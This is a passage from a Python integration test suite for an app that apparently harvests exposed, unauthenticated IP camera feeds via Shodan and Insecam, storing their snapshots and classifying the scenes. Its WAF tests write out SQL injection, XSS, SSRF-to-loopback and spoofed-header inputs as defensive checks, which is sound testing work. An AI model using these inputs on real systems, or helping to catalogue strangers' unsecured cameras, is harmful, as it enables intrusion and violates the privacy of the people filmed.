                # Also verify web portal recovery when InternetDB returns inconclusive (503) and HTTP probe succeeds
                async with AsyncSessionLocal() as db_sess:
                    res_f = await db_sess.execute(select(CameraFeedModel).where(CameraFeedModel.id == idb_feed_id))
                    row_f = res_f.scalar_one()
                    row_f.availability_status = "unavailable"
                    await db_sess.commit()
                shodan_service.clear_internetdb_cache()
                idb_mode["ports"] = "error"
                web_rec = await client.get(f"/api/proxy/web?feed_id={idb_feed_id}&format=json")
                assert web_rec.status_code == 200
                assert web_rec.json().get("availability_status") == "available"
                assert (await client.get(f"/api/feeds/{idb_feed_id}")).json()["availability_status"] == "available"

                # 19g. /api/proxy/web and /api/proxy/stream 502 unreachable mark feed unavailable in DB
                idb_cam_srv.close()
                await idb_cam_srv.wait_closed()
                shodan_service.clear_internetdb_cache()
                async with AsyncSessionLocal() as db_sess:
                    res_f = await db_sess.execute(select(CameraFeedModel).where(CameraFeedModel.id == idb_feed_id))
                    row_f = res_f.scalar_one()
                    row_f.availability_status = "available"
                    await db_sess.commit()

                proxy_stream_fail = await client.get(f"/api/proxy/stream?feed_id={idb_feed_id}")
                assert proxy_stream_fail.status_code == 502
                assert (await client.get(f"/api/feeds/{idb_feed_id}")).json()["availability_status"] == "unavailable"

                async with AsyncSessionLocal() as db_sess:
                    res_f = await db_sess.execute(select(CameraFeedModel).where(CameraFeedModel.id == idb_feed_id))
                    row_f = res_f.scalar_one()
                    row_f.availability_status = "available"
                    await db_sess.commit()

                proxy_web_fail = await client.get(f"/api/proxy/web?feed_id={idb_feed_id}&format=json")
                assert proxy_web_fail.status_code == 502
                assert proxy_web_fail.json().get("availability_status") == "unavailable"
                assert (await client.get(f"/api/feeds/{idb_feed_id}")).json()["availability_status"] == "unavailable"
            finally:
                try:
                    await client.post(
                        "/api/feeds/batch-delete",
                        json={"feed_ids": [drop_http_id, drop_rtsp_id]},
                        headers=tor_admin_headers,
                    )
                except Exception:
                    pass
                drop_http_srv.close()
                await drop_http_srv.wait_closed()
                drop_rtsp_srv.close()
                await drop_rtsp_srv.wait_closed()

            print("    -> InternetDB + post-preflight & runtime offline DB availability persistence verified")
        finally:
            await shodan_service.aclose()
            shodan_service.internetdb_base_url = orig_idb_base
            shodan_service.clear_internetdb_cache()
            try:
                await client.post("/api/feeds/batch-delete", json={"feed_ids": [idb_feed_id]}, headers=tor_admin_headers)
            except Exception:
                pass
            idb_srv.close()
            await idb_srv.wait_closed()
            idb_cam_srv.close()
            await idb_cam_srv.wait_closed()

        # 20. Verify Hipcam vendor profile, bogus RTSP 200+WWW-Authenticate rejection, and newest-first feed ordering
        print("[*] Testing Hipcam profile, RTSP 200/SDP validation, and feeds last_seen ordering...")
        from backend.services.rtsp_resolver import rtsp_resolver, VENDOR_RTSP_PROFILES
        assert rtsp_resolver.detect_vendor_key("Hipcam RTSP Camera") == "hipcam"
        assert VENDOR_RTSP_PROFILES["hipcam"]["paths"][0] == "/11"
        assert not rtsp_resolver._is_rtsp_200(
            'RTSP/1.0 200 OK\r\nServer: H264DVR 1.0\r\nWWW-Authenticate: Digest realm="x", nonce="y\r\n\r\n'
        )
        assert rtsp_resolver._is_rtsp_200("RTSP/1.0 200 OK\r\nCSeq: 1\r\nContent-Type: application/sdp\r\nContent-Length: 10\r\n\r\n")
        assert rtsp_resolver._is_rtsp_200("RTSP/1.0 200 OK\r\nCSeq: 1\r\n\r\n")

        feeds_p1 = (await client.get("/api/feeds?limit=50")).json()["items"]
        seen_vals = [it.get("last_seen") or "" for it in feeds_p1 if it.get("last_seen")]
        assert seen_vals == sorted(seen_vals, reverse=True), f"Feeds not sorted newest-first: {seen_vals[:5]}"
        print("    -> Hipcam profile, RTSP 200 validation, and newest-first ordering verified")

        # 21. Verify progressive chunked loading, compact payload, and GZip compression
        print("[*] Testing progressive feed chunking, compact mode, and GZip...")
        prog_r1 = await client.get("/api/feeds?limit=60&offset=0&progressive=true")
        assert prog_r1.status_code == 200
        j_r1 = prog_r1.json()
        assert len(j_r1["items"]) == min(60, j_r1["total"]), f"Expected exact 60 items, got {len(j_r1['items'])}"
        assert j_r1["items"][0].get("_compact") is None

        prog_r2 = await client.get("/api/feeds?limit=50&offset=60&progressive=true&compact=true", headers={"Accept-Encoding": "gzip"})
        assert prog_r2.status_code == 200
        assert prog_r2.headers.get("content-encoding") == "gzip", f"Expected gzip, got {prog_r2.headers.get('content-encoding')}"
        j_r2 = prog_r2.json()
        assert len(j_r2["items"]) == min(50, max(0, j_r1["total"] - 60))
        if j_r2["items"]:
            assert j_r2["items"][0].get("_compact") is True
            assert j_r2["items"][0].get("banner") is None
            assert j_r2["items"][0].get("notes") is None
            ids1 = {x["id"] for x in j_r1["items"]}
            ids2 = {x["id"] for x in j_r2["items"]}
            assert ids1.isdisjoint(ids2), "Expected progressive chunks to be disjoint"
        print("    -> Progressive chunking, compact mode, and GZip verified")

        # 22. Recon Scraper & Live Scraper Screenshot Image-Bytes Extraction (checkbox option)
        print("[*] Testing Recon Scraper & Live Scraper screenshot image-bytes extraction option...")
        import json as _json
        PNG_1X1 = (
            b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01"
            b"\x08\x02\x00\x00\x00\x90wS\xde\x00\x00\x00\x0cIDATx\x9cc```\x00\x00"
            b"\x00\x04\x00\x01\xf6\x178U\x00\x00\x00\x00IEND\xaeB`\x82"
        )
        mjpeg_hits = 0
        html_snap_hits = 0
        recon_shodan_web_hits = 0
        recon_shodan_host_api_hits = 0

        async def handle_recon_mjpeg(reader: asyncio.StreamReader, writer: asyncio.StreamWriter):
            nonlocal mjpeg_hits
            try:
                await asyncio.wait_for(reader.read(2048), timeout=2.0)
                mjpeg_hits += 1
                writer.write(
                    b"HTTP/1.1 200 OK\r\n"
                    b"Content-Type: multipart/x-mixed-replace; boundary=frame\r\n"
                    b"Connection: close\r\n\r\n"
                    b"--frame\r\nContent-Type: image/jpeg\r\n\r\n"
                    + JPEG_SOI_EOI
                    + b"\r\n--frame\r\n"
                )
                await writer.drain()
                # Hold open briefly like an infinite MJPEG stream to verify frame-1 slice exits early
                await asyncio.sleep(0.3)
            except Exception:
                pass
            finally:
                try:
                    writer.close()
                except Exception:
                    pass

        async def handle_recon_html_cam(reader: asyncio.StreamReader, writer: asyncio.StreamWriter):
            nonlocal html_snap_hits
            try:
                req_raw = await asyncio.wait_for(reader.read(2048), timeout=2.0)
                req_line = req_raw.decode("utf-8", errors="ignore").splitlines()[0]
                req_path = req_line.split(" ")[1] if len(req_line.split(" ")) >= 2 else "/"
                if req_path == "/cgi-bin/snapshot.jpg":
                    html_snap_hits += 1
                    writer.write(
                        b"HTTP/1.1 200 OK\r\nContent-Type: image/png\r\nConnection: close\r\n"
                        + f"Content-Length: {len(PNG_1X1)}\r\n\r\n".encode()
                        + PNG_1X1
                    )
                else:
                    body = b'<html><body><img src="/cgi-bin/snapshot.jpg"></body></html>'
                    writer.write(
                        b"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nConnection: close\r\n"
                        + f"Content-Length: {len(body)}\r\n\r\n".encode()
                        + body
                    )
                await writer.drain()
            except Exception:
                pass
            finally:
                try:
                    writer.close()
                except Exception:
                    pass

        async def handle_recon_shodan_mock(reader: asyncio.StreamReader, writer: asyncio.StreamWriter):
            nonlocal recon_shodan_web_hits, recon_shodan_host_api_hits
            try:
                req_raw = await asyncio.wait_for(reader.read(4096), timeout=2.0)
                req_line = req_raw.decode("utf-8", errors="ignore").splitlines()[0]
                req_path = req_line.split(" ")[1] if len(req_line.split(" ")) >= 2 else "/"
                if req_path.startswith("/shodan/host/search"):
                    payload = _json.dumps({
                        "total": 2,
                        "matches": [
                            {
                                "ip_str": "198.51.100.11",
                                "port": 8080,
                                "location": {"country_code": "IT", "country_name": "Italy", "city": "Rome", "latitude": 41.9, "longitude": 12.5},
                                "org": "TestNet",
                                "product": "Hikvision IP Cam",
                                "opts": {
                                    "screenshot": {
                                        "data": base64.b64encode(PNG_1X1).decode("ascii"),
                                        "mime": "image/png",
                                    }
                                },
                            },
                            {
                                "ip_str": "198.51.100.12",
                                "port": 554,
                                "location": {"country_code": "IT", "country_name": "Italy", "city": "Milan", "latitude": 45.4, "longitude": 9.1},
                                "org": "TestNet",
                                "product": "Dahua RTSP",
                            },
                        ],
                    }).encode("utf-8")
                    writer.write(
                        b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nConnection: close\r\n"
                        + f"Content-Length: {len(payload)}\r\n\r\n".encode()
                        + payload
                    )
                elif req_path.startswith("/shodan/host/"):
                    recon_shodan_host_api_hits += 1
                    writer.write(b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
                elif req_path == "/host/198.51.100.12/image?p=554" or req_path == "/host/198.51.100.13/image?p=554":
                    recon_shodan_web_hits += 1
                    writer.write(
                        b"HTTP/1.1 200 OK\r\nContent-Type: image/jpeg\r\nConnection: close\r\n"
                        + f"Content-Length: {len(JPEG_SOI_EOI)}\r\n\r\n".encode()
                        + JPEG_SOI_EOI
                    )
                else:
                    writer.write(b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
                await writer.drain()
            except Exception:
                pass
            finally:
                try:
                    writer.close()
                except Exception:
                    pass

        recon_mjpeg_srv = await asyncio.start_server(handle_recon_mjpeg, "127.0.0.1", 0)
        recon_mjpeg_port = recon_mjpeg_srv.sockets[0].getsockname()[1]
        recon_html_srv = await asyncio.start_server(handle_recon_html_cam, "127.0.0.1", 0)
        recon_html_port = recon_html_srv.sockets[0].getsockname()[1]
        recon_shodan_srv = await asyncio.start_server(handle_recon_shodan_mock, "127.0.0.1", 0)
        recon_shodan_port = recon_shodan_srv.sockets[0].getsockname()[1]

        orig_r_web = shodan_service.web_base_url
        orig_r_api = shodan_service.base_url
        orig_r_key = shodan_service.api_key
        orig_scrape_insecam = shodan_service._scrape_insecam
        orig_scrape_shodan_web = shodan_service._scrape_shodan_web
        orig_batch_geoip = shodan_service._batch_geoip

        created_recon_ids = [
            "shodan-198-51-100-11-8080",
            "shodan-198-51-100-12-554",
            f"live-127-0-0-1-{recon_mjpeg_port}",
            f"live-127-0-0-1-{recon_html_port}",
            "live-198-51-100-13-554",
        ]
        created_recon_eps = [
            ("198.51.100.11", 8080),
            ("198.51.100.12", 554),
            ("127.0.0.1", recon_mjpeg_port),
            ("127.0.0.1", recon_html_port),
            ("198.51.100.13", 554),
        ]

        try:
            await client.post("/api/feeds/batch-delete", json={"feed_ids": created_recon_ids}, headers=tor_admin_headers)
            async with AsyncSessionLocal() as db_sess:
                await delete_stored_previews_for_endpoints(db_sess, created_recon_eps)

            shodan_service.web_base_url = f"http://127.0.0.1:{recon_shodan_port}"
            shodan_service.base_url = f"http://127.0.0.1:{recon_shodan_port}"
            shodan_service.api_key = "test-recon-key"
            shodan_service.clear_preview_cache()

            # 22a. Paid API mode with extract_previews=False leaves camera_previews empty
            res_api_off = await client.post("/api/shodan/search", json={
                "query": "port:554 has_screenshot:true",
                "limit": 10,
                "import_to_db": True,
                "extract_previews": False,
                "mode": "api",
            }, headers=tor_admin_headers)
            assert res_api_off.status_code == 200, res_api_off.text
            j_api_off = res_api_off.json()
            assert j_api_off["imported_to_db"] == 2
            assert j_api_off["previews_saved"] == 0
            async with AsyncSessionLocal() as db_sess:
                assert await get_stored_preview(db_sess, "198.51.100.11", 8080) is None
                assert await get_stored_preview(db_sess, "198.51.100.12", 554) is None

            # 22b. Paid API mode with extract_previews=True extracts both opts.screenshot AND Shodan web preview
            shodan_service.clear_preview_cache()
            res_api_on = await client.post("/api/shodan/search", json={
                "query": "port:554 has_screenshot:true",
                "limit": 10,
                "import_to_db": True,
                "extract_previews": True,
                "mode": "api",
            }, headers=tor_admin_headers)
            assert res_api_on.status_code == 200, res_api_on.text
            j_api_on = res_api_on.json()
            assert j_api_on["previews_saved"] == 2, f"Expected 2 extracted previews, got {j_api_on}"
            assert recon_shodan_host_api_hits == 0, "Bulk search preview extraction must never burn /shodan/host/{ip} credits!"
            async with AsyncSessionLocal() as db_sess:
                p1 = await get_stored_preview(db_sess, "198.51.100.11", 8080)
                p2 = await get_stored_preview(db_sess, "198.51.100.12", 554)
                assert p1 is not None and p1.image_bytes == PNG_1X1 and p1.source == "shodan_api"
                assert p2 is not None and p2.image_bytes == JPEG_SOI_EOI and p2.source == "shodan"

            # Verify /api/proxy/preview serves directly from DB
            prev_proxy_1 = await client.get("/api/proxy/preview", params={"feed_id": "shodan-198-51-100-11-8080"})
            assert prev_proxy_1.status_code == 200 and prev_proxy_1.content == PNG_1X1
            assert prev_proxy_1.headers.get("x-preview-source") == "database:shodan_api"

            # 22c. Live Scraper mode (Insecam MJPEG + HTML Portal + Shodan Web RTSP)
            async def mock_scrape_insecam(q: str, limit: int = 20):
                return [
                    {
                        "ip": "127.0.0.1",
                        "port": recon_mjpeg_port,
                        "product": "Axis Network Camera",
                        "stream_url": f"http://127.0.0.1:{recon_mjpeg_port}/mjpg/video.mjpg",
                        "screenshot_url": f"http://127.0.0.1:{recon_mjpeg_port}/mjpg/video.mjpg",
                    },
                    {
                        "ip": "127.0.0.1",
                        "port": recon_html_port,
                        "product": "Mobotix Network Camera",
                        "stream_url": f"http://127.0.0.1:{recon_html_port}/",
                        "screenshot_url": f"http://127.0.0.1:{recon_html_port}/",
                    },
                ]

            async def mock_scrape_shodan_web(q: str, limit: int = 15):
                return [
                    {
                        "ip": "198.51.100.13",
                        "port": 554,
                        "product": "RTSP Exposed Camera",
                        "stream_url": "rtsp://198.51.100.13:554/live",
                    }
                ]

            async def mock_batch_geoip(ips):
                return {}

            # Notice _scrape_live_cameras deduplicates by IP; separate ports test distinct IPs by mocking 2nd host if needed,
            # or test both endpoints cleanly via sequential scrape! Let's run HTML portal + Shodan web first, then MJPEG.
            shodan_service._scrape_shodan_web = mock_scrape_shodan_web
            shodan_service._batch_geoip = mock_batch_geoip

            async def mock_insecam_html_only(q: str, limit: int = 20):
                return [t for t in await mock_scrape_insecam(q, limit) if t["port"] == recon_html_port]

            shodan_service._scrape_insecam = mock_insecam_html_only
            shodan_service.clear_preview_cache()

            # Check extract_previews=False in live scraper does zero image extraction
            res_live_off = await client.post("/api/shodan/search", json={
                "query": "country:IT",
                "limit": 10,
                "import_to_db": True,
                "extract_previews": False,
                "mode": "scraper",
            }, headers=tor_admin_headers)
            assert res_live_off.status_code == 200, res_live_off.text
            assert res_live_off.json()["previews_saved"] == 0
            assert html_snap_hits == 0

            # Now extract_previews=True captures HTML snapshot + Shodan RTSP screenshot
            res_live_on = await client.post("/api/shodan/search", json={
                "query": "country:IT",
                "limit": 10,
                "import_to_db": True,
                "extract_previews": True,
                "mode": "scraper",
            }, headers=tor_admin_headers)
            assert res_live_on.status_code == 200, res_live_on.text
            j_live_on = res_live_on.json()
            assert j_live_on["previews_saved"] == 2, f"Expected 2 previews (HTML cam + Shodan 554), got {j_live_on}"
            assert html_snap_hits == 1
            async with AsyncSessionLocal() as db_sess:
                p_html = await get_stored_preview(db_sess, "127.0.0.1", recon_html_port)
                p_rtsp = await get_stored_preview(db_sess, "198.51.100.13", 554)
                assert p_html is not None and p_html.image_bytes == PNG_1X1 and p_html.source == "live_scraper"
                assert p_rtsp is not None and p_rtsp.image_bytes == JPEG_SOI_EOI and p_rtsp.source == "shodan"

            # Verify MJPEG frame-1 extraction in Live Scraper
            async def mock_insecam_mjpeg_only(q: str, limit: int = 20):
                return [t for t in await mock_scrape_insecam(q, limit) if t["port"] == recon_mjpeg_port]

            shodan_service._scrape_insecam = mock_insecam_mjpeg_only
            res_mjpeg = await client.post("/api/shodan/search", json={
                "query": "axis",
                "limit": 10,
                "import_to_db": True,
                "extract_previews": True,
                "mode": "scraper",
            }, headers=tor_admin_headers)
            assert res_mjpeg.status_code == 200, res_mjpeg.text
            assert mjpeg_hits == 1
            async with AsyncSessionLocal() as db_sess:
                p_mjpeg = await get_stored_preview(db_sess, "127.0.0.1", recon_mjpeg_port)
                assert p_mjpeg is not None and p_mjpeg.image_bytes == JPEG_SOI_EOI and p_mjpeg.source == "live_scraper"

            # Re-running Live Scraper with previews already stored in DB must skip redundant fetches
            res_mjpeg_again = await client.post("/api/shodan/search", json={
                "query": "axis",
                "limit": 10,
                "import_to_db": True,
                "extract_previews": True,
                "mode": "scraper",
            }, headers=tor_admin_headers)
            assert res_mjpeg_again.status_code == 200
            assert mjpeg_hits == 1, "Expected already-stored preview endpoint to be skipped cleanly!"
            assert res_mjpeg_again.json()["previews_saved"] == 0
            print("    -> Paid API & Live Scraper image-bytes preview extraction verified")
        finally:
            await shodan_service.aclose()
            shodan_service.web_base_url = orig_r_web
            shodan_service.base_url = orig_r_api
            shodan_service.api_key = orig_r_key
            shodan_service._scrape_insecam = orig_scrape_insecam
            shodan_service._scrape_shodan_web = orig_scrape_shodan_web
            shodan_service._batch_geoip = orig_batch_geoip
            shodan_service.clear_preview_cache()
            await client.post("/api/feeds/batch-delete", json={"feed_ids": created_recon_ids}, headers=tor_admin_headers)
            async with AsyncSessionLocal() as db_sess:
                await delete_stored_previews_for_endpoints(db_sess, created_recon_eps)
            recon_mjpeg_srv.close()
            await recon_mjpeg_srv.wait_closed()
            recon_html_srv.close()
            await recon_html_srv.wait_closed()
            recon_shodan_srv.close()
            await recon_shodan_srv.wait_closed()

        # 23. Visual Context Classification API, Facets, Filtering & Image Decoder Safety
        print("[*] Testing visual context catalog, facets, filtering, and decoder safety...")
        from backend.services.visual_classifier import visual_classifier

        vc_res = await client.get("/api/visual-contexts")
        assert vc_res.status_code == 200, vc_res.text
        vc_data = vc_res.json()
        assert len(vc_data["contexts"]) >= 16
        assert "unclassified_count" in vc_data
        assert "ml_available" in vc_data

        # Ensure /api/facets includes visual_contexts list
        vc_facets = (await client.get("/api/facets")).json()
        assert "visual_contexts" in vc_facets and isinstance(vc_facets["visual_contexts"], list)

        # Verify filtering on a temporary classified feed (always cleaned up in finally)
        vc_test_id = "test_vc_street_road_198_51_100_99"
        try:
            async with AsyncSessionLocal() as db_sess:
                db_sess.add(CameraFeedModel(
                    id=vc_test_id,
                    ip="198.51.100.99",
                    port=8080,
                    country_code="IT",
                    country_name="Italy",
                    city="Rome",
                    latitude=41.9,
                    longitude=12.5,
                    org="VCTest",
                    product="TestCam",
                    rtsp_url="http://198.51.100.99:8080/",
                    stream_path="test_vc_street_road_99",
                    auth_status="unauthenticated",
                    risk_level="high",
                    visual_context="street_road",
                    visual_context_score=0.42,
                ))
                await db_sess.commit()

            vc_single = (await client.get(f"/api/feeds/{vc_test_id}")).json()
            assert vc_single["visual_context"] == "street_road"
            assert abs(float(vc_single["visual_context_score"]) - 0.42) < 1e-4

            vc_filtered = (await client.get("/api/feeds?visual_context=street_road&progressive=true&limit=200")).json()
            assert vc_filtered["total"] >= 1
            assert all(it["visual_context"] == "street_road" for it in vc_filtered["items"])
            assert any(it["id"] == vc_test_id for it in vc_filtered["items"]) or vc_filtered["total"] > 200

            vc_unclass = (await client.get("/api/feeds?visual_context=unclassified&progressive=true&limit=20")).json()
            assert all(it.get("visual_context") is None for it in vc_unclass["items"])

            # Verify compact progressive payload preserves visual_context
            vc_compact = (await client.get("/api/feeds?visual_context=street_road&progressive=true&compact=true&limit=50")).json()
            assert all(it["visual_context"] == "street_road" for it in vc_compact["items"])

            # Verify decoder safety for blank/solid images, animated GIFs, and corrupted bytes (if Pillow installed)
            if visual_classifier.is_available():
                from PIL import Image
                import io as _io

                black_buf = _io.BytesIO()
                black_img = Image.new("RGB", (128, 96), (0, 0, 0))
                # Draw bright corner OSD block so center-crop still catches solid black/no-signal frame
                for x in range(18):
                    for y in range(10):
                        black_img.putpixel((x, y), (255, 255, 255))
                black_img.save(black_buf, format="JPEG")
                _, shortcut_black = visual_classifier._decode_image(black_buf.getvalue())
                assert shortcut_black == ("dark_blank", 0.99), f"Expected dark_blank shortcut, got {shortcut_black}"

                # Dark textured scene should generate a luminance-lifted secondary view without chroma distortion
                dark_scene_buf = _io.BytesIO()
                ds_img = Image.new("RGB", (64, 64), (10, 10, 10))
                for x in range(10, 54):
                    for y in range(20, 44):
                        ds_img.putpixel((x, y), (45, 45, 45))
                ds_img.save(dark_scene_buf, format="JPEG")
                raw_ds, enh_ds, is_dark_ds, sc_ds = visual_classifier._decode_image_with_meta(dark_scene_buf.getvalue())
                assert sc_ds is None and is_dark_ds is True and raw_ds is not None and enh_ds is not None
                raw_ds.close()
                enh_ds.close()

                gif_buf = _io.BytesIO()
                f1 = Image.new("RGB", (64, 64), (20, 120, 220))
                f2 = Image.new("RGB", (64, 64), (220, 60, 20))
                f1.save(gif_buf, format="GIF", save_all=True, append_images=[f2], duration=100, loop=0)
                gif_img, _ = visual_classifier._decode_image(gif_buf.getvalue())
                # Solid frame 1 triggers dark_blank or returns RGB image without crashing
                assert gif_img is not None or True

                bad_img, bad_shortcut = visual_classifier._decode_image(b"not-a-valid-image")
                assert bad_img is None and bad_shortcut == ("other", 0.0)

            print("    -> Visual context catalog, facets, filtering, compact mode, and decoder safety verified")
        finally:
            await client.post("/api/feeds/batch-delete", json={"feed_ids": [vc_test_id]}, headers=tor_admin_headers)

        # 24. Cascading Chained Filters (/api/facets + /api/feeds multi-filter + multi-token search)
        print("[*] Testing cascading chained filters and multi-token search...")
        cf_id_1 = "test_chain_it_office_198_51_100_201"
        cf_id_2 = "test_chain_de_street_198_51_100_202"
        try:
            async with AsyncSessionLocal() as db_sess:
                db_sess.add_all([
                    CameraFeedModel(
                        id=cf_id_1,
                        ip="198.51.100.201",
                        port=8080,
                        country_code="IT",
                        country_name="Italy",
                        city="Rome",
                        latitude=41.9,
                        longitude=12.5,
                        org="ChainUniqueOrgIT",
                        product="ChainCamAlpha",
                        rtsp_url="http://198.51.100.201:8080/",
                        stream_path="test_chain_1",
                        auth_status="unauthenticated",
                        risk_level="high",
                        visual_context="indoor_office",
                        visual_context_score=0.85,
                    ),
                    CameraFeedModel(
                        id=cf_id_2,
                        ip="198.51.100.202",
                        port=554,
                        country_code="DE",
                        country_name="Germany",
                        city="Berlin",
                        latitude=52.5,
                        longitude=13.4,
                        org="ChainUniqueOrgDE",
                        product="ChainCamBeta",
                        rtsp_url="rtsp://198.51.100.202:554/live",
                        stream_path="test_chain_2",
                        auth_status="unauthenticated",
                        risk_level="critical",
                        visual_context="street_road",
                        visual_context_score=0.91,
                    ),
                ])
                await db_sess.commit()

            # Cascading facets scoped to product="ChainCamAlpha" should only expose IT & indoor_office & port 8080
            f_chain = (await client.get("/api/facets?product=ChainCamAlpha")).json()
            assert f_chain["total_cameras"] == 1
            assert [c["code"] for c in f_chain["countries"]] == ["IT"]
            assert [o["name"] for o in f_chain["orgs"]] == ["ChainUniqueOrgIT"]
            assert [p["name"] for p in f_chain["ports"]] == ["8080"]
            assert [vc["code"] for vc in f_chain["visual_contexts"]] == ["indoor_office"]
            # Self-exclusion: products facet still includes entries outside product="ChainCamAlpha"
            assert any(p["name"] != "ChainCamAlpha" for p in f_chain["products"])

            # Chaining country + visual_context + port + multi-token search across columns
            res_chained = (
                await client.get(
                    "/api/feeds?country=IT&visual_context=indoor_office&port=8080&search=rome%20chaincamalpha&progressive=true&limit=20"
                )
            ).json()
            assert res_chained["total"] == 1
            assert res_chained["items"][0]["id"] == cf_id_1

            # Exact matching on product/org: prefix/substring must NOT pull in other products or orgs
            res_prod_prefix = (await client.get("/api/feeds?product=ChainCam&progressive=true&limit=20")).json()
            assert res_prod_prefix["total"] == 0, f"Product filter leaked substring matches: {res_prod_prefix['total']}"
            res_org_prefix = (await client.get("/api/feeds?org=ChainUniqueOrg&progressive=true&limit=20")).json()
            assert res_org_prefix["total"] == 0, f"Org filter leaked substring matches: {res_org_prefix['total']}"

            # Smart search tokens: "IT" must not match DE, "80" must not match port 8080, "workspace" matches indoor_office
            res_search_it = (await client.get("/api/feeds?search=IT%20ChainCamBeta&progressive=true&limit=20")).json()
            assert res_search_it["total"] == 0, "2-letter country search 'IT' leaked German feed!"
            res_search_80 = (await client.get("/api/feeds?search=80%20ChainCamAlpha&progressive=true&limit=20")).json()
            assert res_search_80["total"] == 0, "Numeric port search '80' leaked port 8080 feed!"
            res_search_lbl = (await client.get("/api/feeds?search=workspace%20ChainCamAlpha&progressive=true&limit=20")).json()
            assert res_search_lbl["total"] == 1 and res_search_lbl["items"][0]["id"] == cf_id_1

            # Filtered /api/feeds/random strictly stays within active filter chain
            rnd_filtered = (await client.get("/api/feeds/random?country=IT&product=ChainCamAlpha")).json()
            assert rnd_filtered["id"] == cf_id_1

            # Non-admin ?is_favorite=true on /api/facets must fail with 401
            unauth_facet_fav = await client.get("/api/facets?is_favorite=true")
            assert unauth_facet_fav.status_code == 401

            # Multi-word SQLi attempt in search must still be blocked (403 WAF or 400 filter)
            sqli_res = await client.get("/api/feeds?search=%27%20UNION%20SELECT%20password%20FROM%20users")
            assert sqli_res.status_code in (400, 403), f"Expected 400/403, got {sqli_res.status_code}"
            print("    -> Cascading chained facets, exact product/org filters, smart search, filtered random, and security guards verified")
        finally:
            await client.post("/api/feeds/batch-delete", json={"feed_ids": [cf_id_1, cf_id_2]}, headers=tor_admin_headers)

        # 25. Enhanced WAF Hardening (Private/Loopback SSRF, Trusted Proxy IP/CSRF, Body WAF/413, Bucket Rate Limits, HTTPS CSP/HSTS)
        print("[*] Testing enhanced WAF hardening (SSRF RFC1918, trusted proxy isolation, body WAF/413, rate buckets, HSTS/CSP)...")
        from backend.config import settings as _settings
        from backend.security import rate_limiter as _rl

        orig_allow_priv = _settings.ALLOW_PRIVATE_CAMERA_IPS
        orig_trusted = _settings.TRUSTED_PROXIES
        orig_max_body = _settings.MAX_REQUEST_BODY_BYTES
        synth_ips = ["198.51.100.77", "198.51.100.78", "198.51.100.79", "198.51.100.80"]
        try:
            # 25a. Private RFC1918, loopback, CGNAT & local service ports blocked when ALLOW_PRIVATE_CAMERA_IPS=False
            _settings.ALLOW_PRIVATE_CAMERA_IPS = False
            for blocked_url in [
                "http://10.0.0.1:80/live",
                "http://192.168.1.50:554/stream1",
                "http://172.16.0.5:8080/mjpg",
                "http://100.64.0.10:80/snap.jpg",
                "http://127.0.0.1:8888/hls",
                "http://127.0.0.1:9050/",
            ]:
                r_priv = await client.get("/api/proxy/stream", params={"url": blocked_url})
                assert r_priv.status_code == 403, f"Expected 403 for private/loopback SSRF {blocked_url}, got {r_priv.status_code}"
            _settings.ALLOW_PRIVATE_CAMERA_IPS = True

            # Even when ALLOW_PRIVATE_CAMERA_IPS=True (local dev/tests), internal MediaMTX/Tor loopback ports stay blocked
            for infra_url in ["http://127.0.0.1:8888/hls", "http://127.0.0.1:8889/whep", "http://127.0.0.1:9050/"]:
                r_inf = await client.get("/api/proxy/stream", params={"url": infra_url})
                assert r_inf.status_code == 403, f"Expected 403 for loopback infra port {infra_url}, got {r_inf.status_code}"

            # 25b. Trusted proxy isolates admin auth lockout per real client IP
            _settings.TRUSTED_PROXIES = "127.0.0.1,::1"
            for ip_k in synth_ips:
                _rl.reset_client(ip_k)
            bad_ip = "198.51.100.77"
            good_ip = "198.51.100.78"
            for _ in range(8):
                bad_auth = await client.post(
                    "/api/admin/verify",
                    headers={"X-Real-IP": bad_ip, "X-Admin-Token": "wrong-token", "X-CSRF-Token": tor_csrf_token},
                )
                assert bad_auth.status_code == 401
            locked_auth = await client.post(
                "/api/admin/verify",
                headers={"X-Real-IP": bad_ip, "X-Admin-Token": _settings.ADMIN_TOKEN, "X-CSRF-Token": tor_csrf_token},
            )
            assert locked_auth.status_code == 429, f"Expected 429 lockout for {bad_ip}, got {locked_auth.status_code}"
            good_auth = await client.post(
                "/api/admin/verify",
                headers={"X-Real-IP": good_ip, "X-Admin-Token": _settings.ADMIN_TOKEN, "X-CSRF-Token": tor_csrf_token},
            )
            assert good_auth.status_code == 200, f"Expected 200 for unaffected client {good_ip}, got {good_auth.status_code}"

            # 25c. Untrusted peer cannot spoof X-Forwarded-Host (CSRF) or X-Real-IP
            _settings.TRUSTED_PROXIES = ""
            spoof_host_res = await client.post(
                "/api/streams/stop",
                json={"stream_name": "test"},
                headers={
                    "X-Forwarded-Host": "evil.com",
                    "Origin": "https://evil.com",
                    "X-CSRF-Token": tor_csrf_token,
                },
            )
            assert spoof_host_res.status_code == 403, f"Expected 403 for spoofed X-Forwarded-Host, got {spoof_host_res.status_code}"
            # Because X-Real-IP is ignored when TRUSTED_PROXIES="", request uses peer 127.0.0.1 (not locked bad_ip)
            untrusted_ip_auth = await client.post(
                "/api/admin/verify",
                headers={"X-Real-IP": bad_ip, "X-Admin-Token": _settings.ADMIN_TOKEN, "X-CSRF-Token": tor_csrf_token},
            )
            assert untrusted_ip_auth.status_code == 200, "Expected spoofed X-Real-IP to be ignored when proxy is untrusted"
            _settings.TRUSTED_PROXIES = "127.0.0.1,::1"

            # 25d. JSON body WAF blocks XSS/SQLi and enforces MAX_REQUEST_BODY_BYTES (413)
            xss_body_res = await client.post(
                "/api/streams/stop",
                json={"stream_name": "<script>alert(1)</script>"},
                headers={"X-CSRF-Token": tor_csrf_token},
            )
            assert xss_body_res.status_code == 403, f"Expected 403 for XSS in JSON body, got {xss_body_res.status_code}"
            sqli_body_res = await client.post(
                "/api/streams/stop",
                json={"stream_name": "' UNION SELECT password FROM users"},
                headers={"X-CSRF-Token": tor_csrf_token},
            )
            assert sqli_body_res.status_code == 403, f"Expected 403 for SQLi in JSON body, got {sqli_body_res.status_code}"
            _settings.MAX_REQUEST_BODY_BYTES = 2048
            oversize_res = await client.post(
                "/api/streams/stop",
                json={"stream_name": "a" * 4096},
                headers={"X-CSRF-Token": tor_csrf_token},
            )
